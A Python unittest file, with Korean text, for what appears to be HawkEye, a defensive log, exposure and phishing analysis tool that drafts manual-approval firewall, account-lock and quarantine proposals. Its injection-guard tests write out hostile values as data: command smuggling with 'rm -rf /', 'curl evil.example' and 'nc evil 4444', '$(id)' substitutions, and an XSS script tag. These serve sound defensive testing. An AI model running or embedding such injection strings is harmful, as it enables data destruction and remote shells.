"""HawkEye 6단계 테스트 — 수동 승인 차단 권고 · 알림 페이로드 (표준 라이브러리 unittest).

실행:
    cd hawkeye
    python3 -m unittest discover -s tests -v

검증 범위
--------
* 차단 권고 생성 — 출발지 IP 차단 · 계정 잠금 · 시크릿 폐기 · 포트 제한 · 피싱 격리
* IP/식별자/도메인 화이트리스트와 셸 인젝션 차단 (로그에 섞인 `;` `&&` `$()` 백틱)
* 수동 승인 대기열 — 승인/거절 상태 전이 · 감사 로그 · 초기화 · 승인 스크립트 내보내기
* Slack Block Kit · Discord Embed · 이메일 알림 본문 (외부 전송 없음)
* CLI `--mitigate` · `--alert-format` 및 잘못된 조합
* 웹 API `/api/mitigations/*` · `/api/alerts/preview` · XSS/Host 검사 · CSP 유지
* 버전 1.5.0 · README · dashboard.html 스냅숏 · 네트워크/셸 코드 부재
"""

from __future__ import annotations

import contextlib
import http.client
import json
import re
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from hawkeye import __version__, web  # noqa: E402
from hawkeye.canary import CanaryRegistry  # noqa: E402
from hawkeye.detector import analyze_file  # noqa: E402
from hawkeye.exposure import analyze_exposure_file  # noqa: E402
from hawkeye.models import Alert, Analysis, SEVERITY_CAUTION, SEVERITY_DANGER, verdict_for_score  # noqa: E402
from hawkeye.phishing import analyze_phishing_file  # noqa: E402
from hawkeye.report import analysis_to_dict, render_html  # noqa: E402
from hawkeye.response import (  # noqa: E402
    ALERT_CHANNELS,
    DOC_IP_LABEL,
    INTERNAL_IP_LABEL,
    KIND_BLOCK_IP,
    KIND_CLOSE_PORT,
    KIND_LOCK_ACCOUNT,
    KIND_QUARANTINE_MAIL,
    KIND_ROTATE_SECRET,
    MANUAL_APPROVAL_NOTICE,
    MAX_NOTE,
    MAX_PROPOSALS,
    MITIGATION_KINDS,
    STATUS_APPROVED,
    STATUS_DISMISSED,
    STATUS_PENDING,
    MitigationError,
    MitigationQueue,
    build_mitigations,
    command_is_safe,
    env_name_from_sample,
    format_alert_payload,
    ip_labels,
    normalize_ip,
    safe_domain,
    safe_user,
)

SAMPLES = PROJECT_ROOT / "samples"
SPRAY = SAMPLES / "attack_spray.log"
NORMAL = SAMPLES / "normal.log"
MIXED = SAMPLES / "mixed_artex.log"
PORTS = SAMPLES / "exposure_open_ports.txt"
RISKY_ENV = SAMPLES / "exposure_risky.env"
SAFE_CONF = SAMPLES / "exposure_safe.conf"
PHISH = SAMPLES / "phishing_attack.eml"
SAFE_MAIL = SAMPLES / "phishing_safe.eml"
CANARY_LOG = SAMPLES / "canary_triggered.log"
CANARY_REGISTRY = SAMPLES / "canary_registry.sample.json"


# ---------------------------------------------------------------------------
# 도우미
# ---------------------------------------------------------------------------
@contextlib.contextmanager
def running_server(**kwargs):
    """127.0.0.1 의 빈 포트에 대시보드를 띄우고 (서버, 포트)를 넘긴다."""
    server = web.create_server(port=0, **kwargs)
    thread = threading.Thread(
        target=server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True
    )
    thread.start()
    try:
        yield server, server.server_address[1]
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def request(port: int, method: str, path: str, body=None, headers=None):
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    send_headers = dict(headers or {})
    payload = None
    if body is not None:
        payload = json.dumps(body).encode("utf-8")
        send_headers["Content-Type"] = "application/json"
    try:
        connection.request(method, path, body=payload, headers=send_headers)
        response = connection.getresponse()
        return response.status, response, response.read()
    finally:
        connection.close()


def request_json(port: int, method: str, path: str, body=None, headers=None):
    status, response, data = request(port, method, path, body=body, headers=headers)
    try:
        return status, response, json.loads(data.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return status, response, None


def cli(*args: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        [sys.executable, str(PROJECT_ROOT / "main.py"), *args],
        capture_output=True, text=True, timeout=90,
    )


def kinds_of(proposals) -> set[str]:
    return {item.kind for item in proposals}


def by_kind(proposals, kind: str):
    return [item for item in proposals if item.kind == kind]


def synthetic_analysis(alerts, *, mode: str = "log", source: str = "메모리 테스트",
                       details: dict | None = None) -> Analysis:
    """탐지 규칙을 거치지 않고 경보만으로 Analysis 를 만든다 (검증용)."""
    score = min(100, sum(alert.score for alert in alerts))
    stats = {
        "lines": 1, "events": 1, "unparsed": 0, "auth_fail": 0, "auth_success": 0,
        "web": 0, "process": 0, "network": 0, "other": 0, "unique_ips": 0,
        "unique_users": 0, "top_ip": (None, 0), "first_ts": None, "last_ts": None,
    }
    return Analysis(
        source=source,
        events=[],
        alerts=list(alerts),
        score=score,
        verdict=verdict_for_score(score),
        stats=stats,
        mode=mode,
        summary="",
        details=details or {},
    )


# ---------------------------------------------------------------------------
# 1) 차단 권고 생성
# ---------------------------------------------------------------------------
class LogMitigationTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.analysis = analyze_file(SPRAY)
        cls.proposals = build_mitigations(cls.analysis)

    def test_spray_yields_ip_block_and_account_lock(self) -> None:
        kinds = kinds_of(self.proposals)
        self.assertIn(KIND_BLOCK_IP, kinds)
        self.assertIn(KIND_LOCK_ACCOUNT, kinds)

    def test_ip_block_targets_attacker_address(self) -> None:
        ip_proposals = by_kind(self.proposals, KIND_BLOCK_IP)
        self.assertEqual(len(ip_proposals), 1)
        self.assertEqual(ip_proposals[0].target, "203.0.113.77")

    def test_ip_block_has_ufw_iptables_nginx(self) -> None:
        item = by_kind(self.proposals, KIND_BLOCK_IP)[0]
        tools = {command["tool"] for command in item.commands}
        self.assertEqual(tools, {"ufw", "iptables", "nginx"})
        commands = [command["command"] for command in item.commands]
        self.assertIn("ufw deny from 203.0.113.77", commands)
        self.assertIn("iptables -A INPUT -s 203.0.113.77 -j DROP", commands)
        self.assertIn("deny 203.0.113.77;", commands)

    def test_ip_block_reason_is_korean_and_names_the_ip(self) -> None:
        item = by_kind(self.proposals, KIND_BLOCK_IP)[0]
        self.assertIn("203.0.113.77", item.reason)
        self.assertIn("차단", item.title)
        self.assertIn("방화벽", item.reason)

    def test_ip_block_is_danger_severity(self) -> None:
        self.assertEqual(by_kind(self.proposals, KIND_BLOCK_IP)[0].severity, SEVERITY_DANGER)

    def test_account_lock_targets_deploy(self) -> None:
        item = by_kind(self.proposals, KIND_LOCK_ACCOUNT)[0]
        self.assertEqual(item.target, "deploy")
        commands = [command["command"] for command in item.commands]
        self.assertIn("passwd -l deploy", commands)
        self.assertIn("pkill -KILL -u deploy", commands)

    def test_ids_are_unique_and_well_formed(self) -> None:
        ids = [item.id for item in self.proposals]
        self.assertEqual(len(ids), len(set(ids)))
        for value in ids:
            self.assertRegex(value, r"^MIT-[0-9A-F]{8}$")

    def test_every_proposal_starts_pending_without_decision(self) -> None:
        for item in self.proposals:
            self.assertEqual(item.status, STATUS_PENDING)
            self.assertIsNone(item.decided_at)
            self.assertEqual(item.note, "")

    def test_every_proposal_has_commands_and_reason(self) -> None:
        for item in self.proposals:
            self.assertTrue(item.commands, item.title)
            self.assertTrue(item.reason.strip(), item.title)
            self.assertIn(item.kind, MITIGATION_KINDS)

    def test_documentation_ip_gets_a_label(self) -> None:
        item = by_kind(self.proposals, KIND_BLOCK_IP)[0]
        self.assertIn(DOC_IP_LABEL, item.labels)

    def test_normal_log_has_no_mitigations(self) -> None:
        self.assertEqual(build_mitigations(analyze_file(NORMAL)), [])

    def test_exfiltration_blocks_internal_source_with_label(self) -> None:
        proposals = build_mitigations(analyze_file(MIXED))
        blocks = by_kind(proposals, KIND_BLOCK_IP)
        self.assertEqual(len(blocks), 1)
        self.assertEqual(blocks[0].target, "10.0.4.21")
        self.assertIn(INTERNAL_IP_LABEL, blocks[0].labels)
        self.assertIn("내부 테스트 장비", blocks[0].reason)

    def test_ioc_creates_host_credential_rotation(self) -> None:
        proposals = build_mitigations(analyze_file(MIXED))
        rotations = by_kind(proposals, KIND_ROTATE_SECRET)
        self.assertTrue(any("자격증명" in item.target for item in rotations))

    def test_duplicate_ip_is_merged_into_one_ticket(self) -> None:
        alerts = [
            Alert(rule="login_burst", severity=SEVERITY_DANGER, score=75, reason="반복 로그인",
                  ip="203.0.113.5", count=10),
            Alert(rule="success_after_burst", severity=SEVERITY_CAUTION, score=55,
                  reason="직후 로그인 성공", ip="203.0.113.5", user="root", count=1),
        ]
        proposals = build_mitigations(synthetic_analysis(alerts))
        blocks = by_kind(proposals, KIND_BLOCK_IP)
        self.assertEqual(len(blocks), 1)
        self.assertEqual(blocks[0].rules, ["login_burst", "success_after_burst"])

    def test_proposal_limit_is_respected(self) -> None:
        alerts = [
            Alert(rule="login_burst", severity=SEVERITY_DANGER, score=75, reason="반복",
                  ip=f"203.0.113.{index}", count=5)
            for index in range(1, MAX_PROPOSALS + 15)
        ]
        proposals = build_mitigations(synthetic_analysis(alerts))
        self.assertLessEqual(len(proposals), MAX_PROPOSALS)

    def test_unknown_alert_rule_makes_no_ticket(self) -> None:
        alerts = [Alert(rule="some_info_rule", severity="정보", score=5, reason="참고")]
        self.assertEqual(build_mitigations(synthetic_analysis(alerts)), [])


class ExposureMitigationTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.analysis = analyze_exposure_file(PORTS)
        cls.proposals = build_mitigations(cls.analysis)
        cls.secret_analysis = analyze_exposure_file(RISKY_ENV)
        cls.secret_proposals = build_mitigations(cls.secret_analysis)

    def test_external_ports_become_close_port_tickets(self) -> None:
        targets = {item.target for item in by_kind(self.proposals, KIND_CLOSE_PORT)}
        self.assertIn("6379/tcp", targets)
        self.assertIn("27017/tcp", targets)
        self.assertIn("3306/tcp", targets)

    def test_close_port_commands_use_ufw_and_iptables(self) -> None:
        item = [p for p in self.proposals if p.target == "6379/tcp"][0]
        commands = [command["command"] for command in item.commands]
        self.assertIn("ufw deny 6379/tcp", commands)
        self.assertIn("iptables -A INPUT -p tcp --dport 6379 -j DROP", commands)

    def test_ssh_ticket_warns_about_lockout(self) -> None:
        ssh = [p for p in self.proposals if p.target == "22/tcp"][0]
        self.assertIn("관리 접속 IP", ssh.reason)

    def test_secrets_become_rotation_tickets(self) -> None:
        rotation_targets = {
            item.target for item in by_kind(self.secret_proposals, KIND_ROTATE_SECRET)
        }
        self.assertIn("AWS_SECRET_ACCESS_KEY", rotation_targets)
        self.assertIn("GITHUB_TOKEN", rotation_targets)

    def test_secret_values_are_never_copied_into_commands(self) -> None:
        all_text = " ".join(
            command["command"]
            for item in self.secret_proposals
            for command in item.commands
        )
        self.assertNotIn("wJalrXUtnFEMI", all_text)
        self.assertNotIn("ghp_1234567890", all_text)
        self.assertNotIn("S3cr3tPassw0rd", all_text)

    def test_rotation_uses_env_variable_name_only(self) -> None:
        item = [p for p in self.secret_proposals if p.target == "AWS_SECRET_ACCESS_KEY"][0]
        commands = [command["command"] for command in item.commands]
        self.assertIn("grep -n 'AWS_SECRET_ACCESS_KEY' .env", commands)

    def test_safe_config_has_no_mitigations(self) -> None:
        self.assertEqual(build_mitigations(analyze_exposure_file(SAFE_CONF)), [])


class PhishingMitigationTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.analysis = analyze_phishing_file(PHISH)
        cls.proposals = build_mitigations(cls.analysis)

    def test_sender_domain_gets_quarantine_ticket(self) -> None:
        quarantine = by_kind(self.proposals, KIND_QUARANTINE_MAIL)
        self.assertEqual(quarantine[0].target, "naverr.com")
        self.assertIn("첨부", quarantine[0].title)

    def test_attachment_is_moved_to_quarantine_folder(self) -> None:
        item = by_kind(self.proposals, KIND_QUARANTINE_MAIL)[0]
        commands = [command["command"] for command in item.commands]
        self.assertIn("mv invoice_2026.pdf.exe /var/quarantine/phishing/", commands)

    def test_reply_to_and_return_path_domains_are_blocked(self) -> None:
        targets = {item.target for item in by_kind(self.proposals, KIND_QUARANTINE_MAIL)}
        self.assertIn("paypa1-secure.com", targets)
        self.assertIn("mail-bulk-delivery.top", targets)

    def test_mail_gateway_command_contains_domain(self) -> None:
        item = by_kind(self.proposals, KIND_QUARANTINE_MAIL)[0]
        self.assertTrue(
            any("naverr.com REJECT" in command["command"] for command in item.commands)
        )

    def test_safe_mail_has_no_mitigations(self) -> None:
        self.assertEqual(build_mitigations(analyze_phishing_file(SAFE_MAIL)), [])


class CanaryMitigationTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        registry = CanaryRegistry.load(CANARY_REGISTRY)
        cls.analysis = analyze_file(CANARY_LOG, canary=registry)
        cls.proposals = build_mitigations(cls.analysis)

    def test_fired_token_creates_rotation_ticket(self) -> None:
        rotations = by_kind(self.proposals, KIND_ROTATE_SECRET)
        self.assertTrue(rotations)
        self.assertTrue(all(item.target.startswith("HE-CANARY-") for item in rotations))

    def test_honeypot_requester_is_blocked(self) -> None:
        blocks = by_kind(self.proposals, KIND_BLOCK_IP)
        self.assertEqual(len(blocks), 1)
        self.assertEqual(blocks[0].target, "203.0.113.77")

    def test_token_ticket_mentions_real_credential_rotation(self) -> None:
        item = by_kind(self.proposals, KIND_ROTATE_SECRET)[0]
        self.assertIn("자격증명", item.reason)


# ---------------------------------------------------------------------------
# 2) 인젝션 · 값 검증
# ---------------------------------------------------------------------------
class InjectionGuardTest(unittest.TestCase):
    def test_shell_metacharacters_are_rejected_as_ip(self) -> None:
        for value in (
            "203.0.113.77; rm -rf /",
            "203.0.113.77 && curl evil.example",
            "203.0.113.77 | nc evil 4444",
            "$(id)",
            "`id`",
            "203.0.113.77\nrm -rf /",
        ):
            self.assertIsNone(normalize_ip(value), value)

    def test_invalid_ipv4_is_rejected(self) -> None:
        for value in ("999.1.1.1", "1.2.3", "", "  ", "localhost", "203.0.113.77/24"):
            self.assertIsNone(normalize_ip(value), value)

    def test_valid_ipv4_and_ipv6_are_normalised(self) -> None:
        self.assertEqual(normalize_ip(" 203.0.113.77 "), "203.0.113.77")
        self.assertEqual(normalize_ip("::1"), "::1")
        self.assertEqual(normalize_ip("2001:DB8::1"), "2001:db8::1")

    def test_alert_with_injected_ip_makes_no_ticket(self) -> None:
        alerts = [
            Alert(rule="login_burst", severity=SEVERITY_DANGER, score=75,
                  reason="주입 시도", ip="203.0.113.77; rm -rf /", count=3)
        ]
        proposals = build_mitigations(synthetic_analysis(alerts))
        self.assertEqual(proposals, [])

    def test_injected_ip_never_reaches_a_command(self) -> None:
        alerts = [
            Alert(rule="login_burst", severity=SEVERITY_DANGER, score=75,
                  reason="주입 시도", ip="8.8.8.8 && touch /tmp/pwned", count=3)
        ]
        text = " ".join(
            command["command"]
            for item in build_mitigations(synthetic_analysis(alerts))
            for command in item.commands
        )
        self.assertNotIn("touch", text)
        self.assertNotIn("/tmp/pwned", text)

    def test_user_with_metacharacters_is_rejected(self) -> None:
        self.assertIsNone(safe_user("deploy; id"))
        self.assertIsNone(safe_user("-rf"))
        self.assertIsNone(safe_user(""))
        self.assertEqual(safe_user(" deploy "), "deploy")

    def test_injected_user_makes_no_lock_ticket(self) -> None:
        alerts = [
            Alert(rule="success_after_burst", severity=SEVERITY_CAUTION, score=55,
                  reason="침해 의심", ip="203.0.113.9", user="root; rm -rf /", count=1)
        ]
        proposals = build_mitigations(synthetic_analysis(alerts))
        self.assertEqual([item for item in proposals if item.kind == KIND_LOCK_ACCOUNT], [])

    def test_domain_whitelist(self) -> None:
        self.assertIsNone(safe_domain("evil.com; id"))
        self.assertIsNone(safe_domain("198.51.100.5"))
        self.assertIsNone(safe_domain("..bad.com"))
        self.assertEqual(safe_domain("paypa1-secure.com"), "paypa1-secure.com")

    def test_env_name_extraction(self) -> None:
        self.assertEqual(
            env_name_from_sample("AWS_SECRET_ACCESS_KEY=wJal***EKEY"),
            "AWS_SECRET_ACCESS_KEY",
        )
        self.assertIsNone(env_name_from_sample("debug=True"))
        self.assertIsNone(env_name_from_sample("REDIS_PASS"))
        self.assertIsNone(env_name_from_sample(""))

    def test_command_safety_check(self) -> None:
        self.assertTrue(command_is_safe("ufw deny from 203.0.113.77"))
        self.assertFalse(command_is_safe("echo `id`"))
        self.assertFalse(command_is_safe("echo $(id)"))
        self.assertFalse(command_is_safe("ufw deny x\nrm -rf /"))

    def test_private_and_loopback_labels(self) -> None:
        self.assertIn(INTERNAL_IP_LABEL, ip_labels("127.0.0.1"))
        self.assertIn(INTERNAL_IP_LABEL, ip_labels("10.1.2.3"))
        self.assertIn(INTERNAL_IP_LABEL, ip_labels("192.168.0.10"))
        self.assertIn(DOC_IP_LABEL, ip_labels("203.0.113.77"))
        self.assertEqual(ip_labels("8.8.8.8"), [])


# ---------------------------------------------------------------------------
# 3) 수동 승인 대기열 · 감사 기록
# ---------------------------------------------------------------------------
class MitigationQueueTest(unittest.TestCase):
    def setUp(self) -> None:
        self.analysis = analyze_file(SPRAY)
        self.queue = MitigationQueue.build(self.analysis)
        self.first = self.queue.proposals()[0]
        self.second = self.queue.proposals()[1]

    def test_queue_builds_all_proposals_and_logs_creation(self) -> None:
        self.assertEqual(len(self.queue), len(build_mitigations(self.analysis)))
        self.assertEqual(self.queue.audit[-1]["action"], "build")

    def test_queue_keeps_source_and_mode(self) -> None:
        self.assertTrue(self.queue.source.endswith("attack_spray.log"))
        self.assertEqual(self.queue.mode, "log")

    def test_summary_counts(self) -> None:
        summary = self.queue.summary()
        self.assertEqual(summary["total"], len(self.queue))
        self.assertEqual(summary["pending"], len(self.queue))
        self.assertEqual(summary["approved"], 0)
        self.assertEqual(summary["dismissed"], 0)
        self.assertEqual(set(summary["by_kind"]), set(MITIGATION_KINDS))

    def test_approve_changes_status_and_records_audit(self) -> None:
        item = self.queue.approve(self.first.id, note="운영팀 확인")
        self.assertEqual(item.status, STATUS_APPROVED)
        self.assertEqual(item.status_label, "승인됨")
        self.assertIsNotNone(item.decided_at)
        self.assertEqual(item.note, "운영팀 확인")
        entry = self.queue.audit[-1]
        self.assertEqual(entry["action"], "approve")
        self.assertEqual(entry["from"], STATUS_PENDING)
        self.assertEqual(entry["to"], STATUS_APPROVED)
        self.assertEqual(entry["id"], self.first.id)

    def test_dismiss_changes_status(self) -> None:
        item = self.queue.dismiss(self.second.id, note="정상 자동화")
        self.assertEqual(item.status, STATUS_DISMISSED)
        self.assertEqual(item.status_label, "보류·거절됨")
        self.assertEqual(self.queue.audit[-1]["action"], "dismiss")

    def test_decide_alternative(self) -> None:
        self.queue.decide(self.first.id, "approve")
        self.assertEqual(self.queue.get(self.first.id).status, STATUS_APPROVED)

    def test_unknown_id_raises(self) -> None:
        with self.assertRaises(MitigationError) as ctx:
            self.queue.approve("MIT-NOPE")
        self.assertIn("알 수 없는", str(ctx.exception))

    def test_invalid_decision_raises(self) -> None:
        with self.assertRaises(MitigationError) as ctx:
            self.queue.decide(self.first.id, "maybe")
        self.assertIn("approve", str(ctx.exception))

    def test_empty_id_raises(self) -> None:
        with self.assertRaises(MitigationError):
            self.queue.approve("")

    def test_note_newlines_are_flattened_and_truncated(self) -> None:
        item = self.queue.approve(self.first.id, note="1줄\n2줄\r\n3줄")
        self.assertEqual(item.note, "1줄 2줄 3줄")
        long_item = self.queue.approve(self.first.id, note="가" * (MAX_NOTE + 50))
        self.assertEqual(len(long_item.note), MAX_NOTE)

    def test_redecision_is_allowed_and_logged(self) -> None:
        self.queue.approve(self.first.id)
        item = self.queue.dismiss(self.first.id, note="다시 검토")
        self.assertEqual(item.status, STATUS_DISMISSED)
        self.assertEqual(self.queue.audit[-1]["from"], STATUS_APPROVED)

    def test_filter_by_status(self) -> None:
        self.queue.approve(self.first.id)
        self.assertEqual([item.id for item in self.queue.proposals(STATUS_APPROVED)],
                         [self.first.id])
        self.assertEqual(len(self.queue.proposals(STATUS_PENDING)), len(self.queue) - 1)

    def test_reset_returns_to_pending_and_keeps_audit(self) -> None:
        self.queue.approve(self.first.id, note="승인")
        before = len(self.queue.audit)
        self.queue.reset()
        self.assertEqual(self.queue.summary()["pending"], len(self.queue))
        self.assertIsNone(self.queue.get(self.first.id).decided_at)
        self.assertEqual(self.queue.get(self.first.id).note, "")
        self.assertGreater(len(self.queue.audit), before)
        self.assertEqual(self.queue.audit[-1]["action"], "reset")

    def test_to_list_is_json_ready(self) -> None:
        payload = self.queue.to_list()
        json.dumps(payload, ensure_ascii=False)
        first = payload[0]
        for key in ("id", "kind", "kind_label", "title", "target", "severity",
                    "reason", "commands", "status", "status_label", "note", "rules"):
            self.assertIn(key, first)
        self.assertIsInstance(first["commands"][0], dict)

    def test_state_exposes_summary_audit_and_script(self) -> None:
        state = self.queue.state()
        self.assertTrue(state["ok"])
        self.assertEqual(state["notice"], MANUAL_APPROVAL_NOTICE)
        self.assertIn("script", state)
        self.assertIn("audit", state)
        self.assertEqual(len(state["statuses"]), 3)
        self.assertEqual([item["value"] for item in state["channels"]], list(ALERT_CHANNELS))

    def test_empty_queue_state_has_no_proposals(self) -> None:
        empty = MitigationQueue()
        self.assertEqual(empty.summary()["total"], 0)
        self.assertIn("승인된 조치가 없습니다", empty.export_approved_script())


# ---------------------------------------------------------------------------
# 4) 승인 스크립트 내보내기
# ---------------------------------------------------------------------------
class ScriptExportTest(unittest.TestCase):
    def setUp(self) -> None:
        self.queue = MitigationQueue.build(analyze_file(SPRAY))

    def test_empty_export_is_a_readable_shell_script(self) -> None:
        script = self.queue.export_approved_script()
        self.assertTrue(script.startswith("#!/usr/bin/env bash"))
        self.assertIn("승인된 조치가 없습니다", script)
        self.assertIn("끝", script)

    def test_only_approved_commands_are_exported(self) -> None:
        block = [item for item in self.queue if item.kind == KIND_BLOCK_IP][0]
        lock = [item for item in self.queue if item.kind == KIND_LOCK_ACCOUNT][0]
        self.queue.approve(block.id, note="차단 승인")
        script = self.queue.export_approved_script()
        self.assertIn("ufw deny from 203.0.113.77", script)
        self.assertIn("iptables -A INPUT -s 203.0.113.77 -j DROP", script)
        self.assertIn("deny 203.0.113.77;", script)
        self.assertNotIn("passwd -l deploy", script)
        self.assertEqual(script.count("[MIT-"), 1)
        self.assertEqual(lock.status, STATUS_PENDING)

    def test_script_has_header_warning_and_undo(self) -> None:
        block = [item for item in self.queue if item.kind == KIND_BLOCK_IP][0]
        self.queue.approve(block.id)
        script = self.queue.export_approved_script()
        self.assertIn("실행하지 않았습니다", script)
        self.assertIn("되돌리기", script)
        self.assertIn("ufw delete deny from 203.0.113.77", script)
        self.assertIn("승인된 조치: 1건 / 전체", script)

    def test_script_never_runs_shell_for_us(self) -> None:
        block = [item for item in self.queue if item.kind == KIND_BLOCK_IP][0]
        self.queue.approve(block.id)
        script = self.queue.export_approved_script()
        for token in ("subprocess", "os.system", "eval(", "socket"):
            self.assertNotIn(token, script)

    def test_note_cannot_inject_a_new_command_line(self) -> None:
        block = [item for item in self.queue if item.kind == KIND_BLOCK_IP][0]
        self.queue.approve(block.id, note="정상\nrm -rf /")
        script = self.queue.export_approved_script()
        for line in script.splitlines():
            if "rm -rf" in line:
                self.assertTrue(line.startswith("#"), line)

    def test_export_does_not_create_files(self) -> None:
        block = [item for item in self.queue if item.kind == KIND_BLOCK_IP][0]
        self.queue.approve(block.id)
        with tempfile.TemporaryDirectory() as tmp:
            before = set(Path(tmp).iterdir())
            self.queue.export_approved_script()
            self.assertEqual(set(Path(tmp).iterdir()), before)


# ---------------------------------------------------------------------------
# 5) 알림 페이로드
# ---------------------------------------------------------------------------
class AlertPayloadTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.analysis = analyze_file(SPRAY)

    def test_slack_payload_is_block_kit_json(self) -> None:
        payload = json.loads(format_alert_payload(self.analysis, "slack"))
        self.assertIn("text", payload)
        self.assertIn("blocks", payload)
        self.assertEqual(payload["blocks"][0]["type"], "header")
        text = json.dumps(payload, ensure_ascii=False)
        self.assertIn("위험", text)
        self.assertIn("차단 권고", text)

    def test_discord_payload_is_embed_json(self) -> None:
        payload = json.loads(format_alert_payload(self.analysis, "discord"))
        self.assertIn("content", payload)
        embed = payload["embeds"][0]
        self.assertEqual(embed["color"], 0xF85149)
        names = [field["name"] for field in embed["fields"]]
        self.assertIn("판정", names)
        self.assertIn("대상", names)

    def test_email_payload_is_plain_text(self) -> None:
        text = format_alert_payload(self.analysis, "email")
        self.assertTrue(text.startswith("제목: [HawkEye][위험]"))
        self.assertIn("HawkEye 방어 알림", text)
        self.assertIn("차단 권고", text)
        self.assertIn("보내지 않았습니다", text)

    def test_all_payloads_carry_alerts_and_mitigations(self) -> None:
        text = format_alert_payload(self.analysis, "email")
        self.assertIn("기계 속도 로그인", text)
        self.assertIn("ufw deny from 203.0.113.77", text)

    def test_channel_name_is_case_insensitive(self) -> None:
        self.assertEqual(
            format_alert_payload(self.analysis, " Slack ")[:20],
            format_alert_payload(self.analysis, "slack")[:20],
        )

    def test_unknown_channel_raises(self) -> None:
        for value in ("teams", "", "sms"):
            with self.assertRaises(MitigationError):
                format_alert_payload(self.analysis, value)

    def test_safe_analysis_payload(self) -> None:
        analysis = analyze_file(NORMAL)
        text = format_alert_payload(analysis, "email")
        self.assertIn("[안전]", text)
        self.assertIn("기준을 넘은 탐지 근거가 없습니다", text)

    def test_payload_reflects_approval_status(self) -> None:
        queue = MitigationQueue.build(self.analysis)
        block = [item for item in queue if item.kind == KIND_BLOCK_IP][0]
        queue.approve(block.id)
        text = format_alert_payload(self.analysis, "email", queue)
        self.assertIn("[승인됨]", text)

    def test_secret_values_do_not_leak_into_payload(self) -> None:
        analysis = analyze_exposure_file(RISKY_ENV)
        for channel in ALERT_CHANNELS:
            text = format_alert_payload(analysis, channel)
            self.assertNotIn("wJalrXUtnFEMI", text)
            self.assertNotIn("ghp_1234567890", text)
            self.assertNotIn("S3cr3tPassw0rd", text)

    def test_phishing_payload_names_the_sender_domain(self) -> None:
        text = format_alert_payload(analyze_phishing_file(PHISH), "email")
        self.assertIn("naverr.com", text)
        self.assertIn("피싱", text)

    def test_payload_mentions_manual_approval(self) -> None:
        text = format_alert_payload(self.analysis, "email")
        self.assertIn("자동 차단 없음", text)


# ---------------------------------------------------------------------------
# 6) 보고서 연동
# ---------------------------------------------------------------------------
class ReportIntegrationTest(unittest.TestCase):
    def test_json_has_mitigations_summary(self) -> None:
        data = analysis_to_dict(analyze_file(SPRAY))
        self.assertIn("mitigations", data)
        self.assertGreaterEqual(data["mitigations"]["total"], 2)
        self.assertEqual(data["mitigations"]["proposals"][0]["status"], STATUS_PENDING)

    def test_html_contains_mitigation_section(self) -> None:
        page = render_html(analyze_file(SPRAY))
        self.assertIn("차단 권고", page)
        self.assertIn("ufw deny from 203.0.113.77", page)
        self.assertIn("복사용 미리보기", page)

    def test_html_escapes_injected_reason(self) -> None:
        alerts = [
            Alert(rule="login_burst", severity=SEVERITY_DANGER, score=75,
                  reason="<script>alert(1)</script>", ip="8.8.4.4", count=2)
        ]
        page = render_html(synthetic_analysis(alerts))
        self.assertNotIn("<script>alert(1)</script>", page)
        self.assertIn("&lt;script&gt;", page)

    def test_safe_html_says_no_recommendation(self) -> None:
        page = render_html(analyze_file(NORMAL))
        self.assertIn("자동으로 도출된 차단 권고가 없습니다", page)


# ---------------------------------------------------------------------------
# 7) CLI
# ---------------------------------------------------------------------------
class CliMitigateTest(unittest.TestCase):
    def test_mitigate_prints_tickets_and_commands(self) -> None:
        result = cli(str(SPRAY), "--mitigate", "--no-color")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("차단 권고 (수동 승인 대기)", result.stdout)
        self.assertIn("ufw deny from 203.0.113.77", result.stdout)
        self.assertIn("iptables -A INPUT -s 203.0.113.77 -j DROP", result.stdout)
        self.assertIn("deny 203.0.113.77;", result.stdout)
        self.assertIn("HawkEye는 어떤 명령도 실행하지 않습니다", result.stdout)

    def test_mitigate_on_safe_log(self) -> None:
        result = cli(str(NORMAL), "--mitigate", "--no-color")
        self.assertEqual(result.returncode, 0)
        self.assertIn("자동으로 도출된 차단 권고가 없습니다", result.stdout)

    def test_mitigate_exposure(self) -> None:
        result = cli("--exposure", str(PORTS), "--mitigate", "--no-color")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("ufw deny 6379/tcp", result.stdout)

    def test_alert_format_slack_only_prints_json(self) -> None:
        result = cli(str(SPRAY), "--alert-format", "slack", "--no-color")
        self.assertEqual(result.returncode, 2, result.stderr)
        payload = json.loads(result.stdout)
        self.assertEqual(payload["blocks"][0]["type"], "header")
        self.assertNotIn("🛡️  HawkEye — ARTEX", result.stdout)

    def test_alert_format_discord(self) -> None:
        result = cli(str(SPRAY), "--alert-format", "discord")
        payload = json.loads(result.stdout)
        self.assertIn("embeds", payload)

    def test_alert_format_email(self) -> None:
        result = cli("--phishing", str(PHISH), "--alert-format", "email")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("제목: [HawkEye][위험]", result.stdout)
        self.assertIn("naverr.com", result.stdout)

    def test_alert_format_rejects_unknown_channel(self) -> None:
        result = cli(str(SPRAY), "--alert-format", "teams")
        self.assertEqual(result.returncode, 2)
        self.assertIn("invalid choice", result.stderr)

    def test_mitigate_with_serve_is_rejected(self) -> None:
        result = cli(str(SPRAY), "--mitigate", "--serve")
        self.assertEqual(result.returncode, 3)
        self.assertIn("--serve", result.stderr)

    def test_alert_format_with_serve_is_rejected(self) -> None:
        result = cli(str(SPRAY), "--alert-format", "slack", "--serve")
        self.assertEqual(result.returncode, 3)

    def test_mitigate_with_canary_generate_is_rejected(self) -> None:
        result = cli("--canary-generate", "--mitigate")
        self.assertEqual(result.returncode, 3)

    def test_mitigate_with_list_rules_is_rejected(self) -> None:
        result = cli("--list-rules", "--mitigate", "--default-rules")
        self.assertEqual(result.returncode, 3)

